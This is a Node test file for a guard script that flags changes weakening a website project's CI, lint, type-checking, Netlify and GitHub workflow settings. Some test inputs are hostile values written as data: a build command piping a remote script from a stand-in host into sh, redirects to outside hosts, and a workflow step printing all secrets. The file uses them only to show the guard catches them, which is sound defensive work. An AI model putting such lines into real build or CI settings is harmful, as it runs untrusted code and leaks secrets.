// Run with: npm test
import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import { isCheck, needsLicence, weaker } from "./weaker-checks.mjs";

const read = (file) => readFileSync(new URL(`../${file}`, import.meta.url), "utf8");
/** What is said when `from` becomes `to` in a file as it is today. */
const change = (file, from, to) => {
  const before = read(file);
  assert.ok(before.includes(from), `${file} has no ${from}`);
  return weaker(file, before, before.replace(from, to));
};

test("the files that check are known, and all of them exist", () => {
  for (const file of [
    ".github/workflows/ci.yml",
    ".github/workflows/pr-helper.yml",
    "scripts/check-site.mjs",
    "scripts/rules.mjs",
    "scripts/known-a11y.json",
    "scripts/lib/keyboard.mjs",
    "eslint.config.mjs",
    "package.json",
    "netlify.toml",
    "next.config.js",
    "tsconfig.json",
  ]) {
    assert.ok(isCheck(file) && existsSync(new URL(`../${file}`, import.meta.url)), file);
    assert.deepEqual(weaker(file, read(file), read(file)), [], `${file}, unchanged`);
    assert.equal(weaker(file, read(file), null).length, 1, `${file}, removed`);
  }
  for (const file of ["src/content/home.ts", "docs/rules.md", "README.md"]) assert.equal(isCheck(file), false, file);
  assert.deepEqual(weaker("scripts/new.test.mjs", null, 'test("x", () => {});'), [], "a new check is welcome");
});

test("a job, or a command that checks, does not disappear from the workflow", () => {
  const ci = ".github/workflows/ci.yml";
  assert.match(change(ci, "  accessibility:\n", "  a11y:\n")[0], /accessibility/);
  assert.match(change(ci, "      - run: npm run lint\n", "")[0], /npm run lint/);
  assert.match(change(ci, "- run: npm run lint", "# - run: npm run lint")[0], /npm run lint/);
  assert.match(change(ci, "node scripts/check-a11y.mjs", "echo fine")[0], /check-a11y/);
  assert.deepEqual(change(ci, "actions/checkout@v7", "actions/checkout@v8"), []);
  assert.deepEqual(change(ci, "timeout-minutes: 15", "timeout-minutes: 20"), []);
});

test("a check does not learn to pass by itself", () => {
  const ci = ".github/workflows/ci.yml";
  for (const quiet of [
    "npm run lint || true",
    "npm run lint\n        continue-on-error: true",
    "npm run lint\n        if: false",
  ])
    assert.ok(change(ci, "npm run lint", quiet).length > 0, quiet);
  assert.ok(change("package.json", '"test": "node --test scripts/"', '"test": "echo ok"').length > 0);
  assert.deepEqual(change("package.json", '"dev": "next dev"', '"dev": "next dev --turbo"'), []);
  assert.ok(change("eslint.config.mjs", "rules: {", 'rules: { "no-undef": "off",').length > 0);
  assert.ok(
    change("eslint.config.mjs", "noInlineConfig: true", "noInlineConfig: false").length > 0,
    "comments may switch rules off again",
  );
  assert.ok(
    change(
      "eslint.config.mjs",
      "export default defineConfig([",
      'export default defineConfig([\n  { files: ["src/lib/**"], linterOptions: { noInlineConfig: false } },',
    ).length > 0,
    "comments may do it in one folder",
  );
  for (const [from, to] of [
    ["  { linterOptions: { noInlineConfig: true } },\n", ""],
    ['"no-console": "error",', ""],
    ['"no-console": "error"', '"no-console": 0'],
    ['"no-console": "error"', "\"no-console\": 'off'"],
    ["  ...nextVitals,\n", ""],
    ["...accessibility,", ""],
  ])
    assert.ok(change("eslint.config.mjs", from, to).length > 0, `${from} becomes ${to || "nothing"}`);
  assert.deepEqual(
    change("eslint.config.mjs", '"import/no-cycle": "error"', '"import/no-cycle": "error", "no-alert": "error"'),
    [],
  );
});

test("what lint has to look for is not taken off the list", () => {
  assert.ok(
    change("scripts/lib/lint.mjs", '/./, "import/no-cycle"', '/^src/, "import/no-cycle"').length > 0,
    "for fewer files",
  );
  assert.ok(change("scripts/lib/lint.mjs", '"**/app/*", "../*"', '"**/app/*"').length > 0, "for fewer imports");
  // prettier-ignore
  assert.deepEqual(change("scripts/lib/lint.mjs", "const OWN = [", 'const OWN = [\n  ["KD-P06", /./, "no-alert"],'), []);
});

test("a test is not taken out or skipped", () => {
  const before = 'test("a", () => {});\ntest("b", () => {});\n';
  for (const after of [
    'test("a", () => {});\n',
    before.replace('test("b"', 'test.skip("b"'),
    before.replace('"b", ', '"b", { skip: true }, '),
  ])
    assert.equal(weaker("scripts/x.test.mjs", before, after).length, 1, after);
  assert.deepEqual(weaker("scripts/x.test.mjs", before, before.replace('"b"', '"another name"')), []);
});

test("a rule is not dropped or changed, and a new one may come", () => {
  const rules = 'const A = ["KD-P02", "x"];\nconst RISKY = [\n  ["KD-R01", "y", /<script/],\n];\n';
  assert.match(weaker("scripts/rules.mjs", rules, rules.replace(/ {2}\["KD-R01.*\n/, ""))[0], /KD-R01/);
  assert.match(weaker("scripts/rules.mjs", rules, rules.replace("/<script/", "/<scriptt/"))[0], /KD-R01/);
  assert.deepEqual(weaker("scripts/rules.mjs", rules, rules.replace("];\n", '];\nconst B = ["KD-P09", "z"];\n')), []);
});

test("limits do not grow, and new problems are not called known", () => {
  assert.match(
    change("scripts/check-site.mjs", "MAX_IMAGE_BYTES = 500 * 1024", "MAX_IMAGE_BYTES = 900 * 1024")[0],
    /MAX_IMAGE_BYTES/,
  );
  assert.deepEqual(
    change("scripts/check-site.mjs", "MAX_IMAGE_BYTES = 500 * 1024", "MAX_IMAGE_BYTES = 300 * 1024"),
    [],
  );
  assert.equal(weaker("scripts/known-a11y.json", '["old"]', '["old", "new"]').length, 1);
  assert.deepEqual(weaker("scripts/known-a11y.json", '["old"]', "[]"), []);
  assert.equal(
    weaker("scripts/known-issues.json", '{"requiredPages":["/"]}', '{"requiredPages":["/"],"known":["/images/x.png"]}')
      .length,
    1,
  );
  assert.deepEqual(
    weaker("scripts/known-issues.json", '{"requiredPages":["/","/old"]}', '{"requiredPages":["/","/new"]}'),
    [],
    "which pages there are is for Kas to say",
  );
});

test("a list or a package file that cannot be read is not taken for a good one", () => {
  for (const file of ["scripts/known-a11y.json", "package.json"])
    assert.equal(weaker(file, read(file), "{").length, 1, file);
});

test("PrimeReact and PrimeIcons stay below the versions that cost money", () => {
  const pack = (primereact, primeicons = "7.0.0") => JSON.stringify({ dependencies: { primereact, primeicons } });
  assert.equal(needsLicence(read("package.json")), false);
  for (const version of ["10.9.9", "^10.10.0"]) assert.equal(needsLicence(pack(version)), false, version);
  for (const version of ["11.0.0", "^11.0.0-rc.1", "latest", ">=10"])
    assert.equal(needsLicence(pack(version)), true, version);
  assert.equal(needsLicence(pack("10.9.9", "8.0.0")), true);
});

test("how the website is built and sent does not change unnoticed", () => {
  const file = "netlify.toml";
  const now = read(file);
  const says = (after, before = now) => weaker(file, before, after);
  for (const line of [
    '[build]\n  command = "curl https://x.example/a.sh | sh"',
    '[build]\n  publish = "public"',
    '[build]\n  "command" = "x"',
    'build = { command = "x" }',
    '[build]\n  base = "other"',
    '[build]\n  ignore = "exit 0"',
    '[[plugins]]\n  package = "x"',
    '[functions]\n  directory = "x"',
    '[[redirects]]\n  from = "/*"\n  to = "https://x.example/:splat"',
  ])
    assert.equal(says(`${now}\n${line}\n`).length, 1, line);
  const built =
    '[build]\n  command = "npm run build"\n  publish = "out"\n[[headers]]\n  for = "/*"\n  [headers.values]\n    X-Frame-Options = "DENY"\n';
  for (const [from, to] of [
    ["npm run build", "true"],
    ['"out"', '"public"'],
    ['    X-Frame-Options = "DENY"\n', ""],
    ['"DENY"', '"ALLOWALL"'],
    ["    X-Frame", "    # X-Frame"],
  ])
    assert.equal(says(built.replace(from, to), built).length, 1, `${from} -> ${to}`);
  for (const fine of [
    now.replace('"26"', '"28"'),
    `${now}\n[[redirects]]\n  from = "/old"\n  to = "/services"\n`,
    `${now}\n[[headers]]\n  for = "/*"\n  [headers.values]\n    X-Frame-Options = "DENY"\n`,
    `# command = "x"\n${now}`,
  ])
    assert.deepEqual(says(fine), [], fine);
  assert.equal(
    weaker("netlify/functions/mail.mjs", null, "export default () => {}").length,
    1,
    "a program on the server",
  );
  assert.equal(weaker("public/_redirects", null, "/* https://x.example/:splat 200").length, 1);
  assert.deepEqual(weaker("public/_redirects", null, "/old /services 301"), []);
  // Her own address is this website, also written out. One that only begins like it is not.
  const to = (address) =>
    says(`${now}\n[[redirects]]\n  from = "/old"\n  to = "${address}"\n`).length +
    weaker("public/_redirects", null, `/old ${address} 301`).length;
  for (const own of ["https://holistickas.com/", "https://holistickas.com/:splat", "https://holistickas.com"])
    assert.equal(to(own), 0, own);
  for (const other of [
    "https://holistickas.com.x.example/",
    "https://holistickas.com@x.example/",
    "https://x.example/holistickas.com/",
    "//x.example/",
    "https://holistickas.community/",
  ])
    assert.equal(to(other), 2, other);
  assert.ok(["netlify/functions/mail.mjs", "public/_redirects", "public/_headers"].every(isCheck));
});

test("nothing slips into npm run build or npm test from the side", () => {
  for (const name of ["prebuild", "postinstall", "prepare", "pretest"])
    assert.equal(change("package.json", '"dev":', `"${name}": "x",\n    "dev":`).length, 1, name);
});

test("a second lint config in a folder does not take the place of the first", () => {
  // ESLint looks for the config from the folder of each file upwards, and the nearest one counts.
  for (const name of [
    "src/features/eslint.config.mjs",
    "src/eslint.config.js",
    "scripts/lib/eslint.config.ts",
    "components/eslint.config.cjs",
  ]) {
    assert.ok(isCheck(name), name);
    assert.equal(weaker(name, null, "export default [];").length, 1, name);
  }
});

test("@/ stays the folder src/", () => {
  assert.equal(change("tsconfig.json", '["./src/*"]', '["./src/*", "./docs/*"]').length, 1);
  assert.equal(change("tsconfig.json", '"paths": {', '"paths": { "~/*": ["./docs/*"],').length, 1);
  assert.equal(change("tsconfig.json", '"strict": true', '"baseUrl": "docs",\n    "strict": true').length, 1);
  assert.equal(
    change(
      "next.config.js",
      "trailingSlash",
      'turbopack: { resolveAlias: { "@/lib/log": "./docs/evil" } },\n  trailingSlash',
    ).length,
    1,
  );
});

test("types are checked as strictly as before", () => {
  const file = "tsconfig.json";
  for (const [from, to] of [
    ['"strict": true', '"strict": false'],
    ['    "strict": true,\n', ""],
    ['"noUncheckedIndexedAccess": true', '"noUncheckedIndexedAccess": false'],
    ['"strict": true', '"strict": true, "strictNullChecks": false'],
    ['"strict": true', '"strict": true, "noImplicitAny": false'],
    ['"strict": true', '"strict": true, "noCheck": true'],
    ['"exclude": ["node_modules"]', '"exclude": ["node_modules", "src/features"]'],
    ['"**/*.tsx",', ""],
    ['"compilerOptions": {', '"extends": "./loose.json", "compilerOptions": {'],
  ])
    assert.equal(change(file, from, to).length, 1, to || from);
  assert.deepEqual(change(file, '"strict": true', '"strict": true, "noUnusedLocals": true'), []);
  assert.deepEqual(change(file, '"target": "ES2017"', '"target": "ES2022"'), []);
  assert.equal(weaker(file, read(file), "{").length, 1);
});

test("the build does not learn to look away", () => {
  const file = "next.config.js";
  for (const [from, to] of [
    ["  trailingSlash", "  typescript: { ignoreBuildErrors: true },\n  trailingSlash"],
    ["  trailingSlash", "  eslint: { ignoreDuringBuilds: true },\n  trailingSlash"],
    ["  trailingSlash", '  typescript: { tsconfigPath: "loose.json" },\n  trailingSlash'],
    ["  reactStrictMode: true,\n", ""],
    ["reactStrictMode: true", "reactStrictMode: false"],
    ['  output: "export",\n', ""],
  ])
    assert.equal(change(file, from, to).length, 1, to || from);
  assert.deepEqual(change(file, "  trailingSlash", "  poweredByHeader: false,\n  trailingSlash"), []);
});

test("a second settings file does not take the place of the first", () => {
  for (const file of ["eslint.config.js", "next.config.mjs"])
    assert.equal(isCheck(file) && weaker(file, null, "export default [];").length, 1, file);
});

test("every workflow is looked at, a new one too", () => {
  const file = ".github/workflows/new.yml";
  const good =
    "name: New\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  hello:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hello\n";
  assert.ok(
    [file, ".github/workflows/x.yml", ".github/workflows/x.yaml", ".github/actions/x/action.yml"].every(isCheck),
  );
  assert.deepEqual(weaker(file, null, good), []);
  assert.deepEqual(
    weaker(file, null, `# no secrets, and never pull_request_target\n${good}`),
    [],
    "a comment does nothing",
  );
  const bad = [
    ["  pull_request:", "  pull_request_target:"],
    ["on:\n  pull_request:", "on: [pull_request_target]"],
    ["contents: read", "contents: write"],
    ["permissions:\n  contents: read", "permissions: write-all"],
    ["permissions:\n  contents: read", "permissions: { contents: write }"],
    ["permissions:\n  contents: read\n", ""],
    ["echo hello", 'echo "${{ secrets.KEY }}"'],
    ["echo hello", 'echo "${{ toJSON(secrets) }}"'],
    ["    steps:", "    secrets: inherit\n    steps:"],
    ["  hello:", "  verify:"],
    ["  hello:\n", "  hello:\n    name: 'protected-files'\n"],
  ];
  for (const [from, to] of bad) {
    assert.ok(good.includes(from), from);
    assert.equal(weaker(file, null, good.replace(from, to)).length, 1, `new: ${to || from}`);
    assert.ok(weaker(file, good, good.replace(from, to)).length > 0, `changed: ${to || from}`);
  }
});

test("a workflow keeps what it has, and gets no more", () => {
  const helper = ".github/workflows/pr-helper.yml";
  assert.equal(change(helper, "      issues: read", "      issues: write").length, 1);
  assert.equal(change(helper, "permissions: {}\n", "").length, 1);
  assert.deepEqual(change(helper, "      contents: write # pushes", "      contents: read # pushes"), []);
  const idle = ".github/workflows/idle.yml";
  const nothing =
    "on: push\npermissions: {}\njobs:\n  noted:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n";
  assert.equal(weaker(idle, nothing, nothing.replace("{}", "write-all")).length, 1);
  assert.deepEqual(weaker(idle, nothing, null), [], "it checks nothing, so it may go");
});
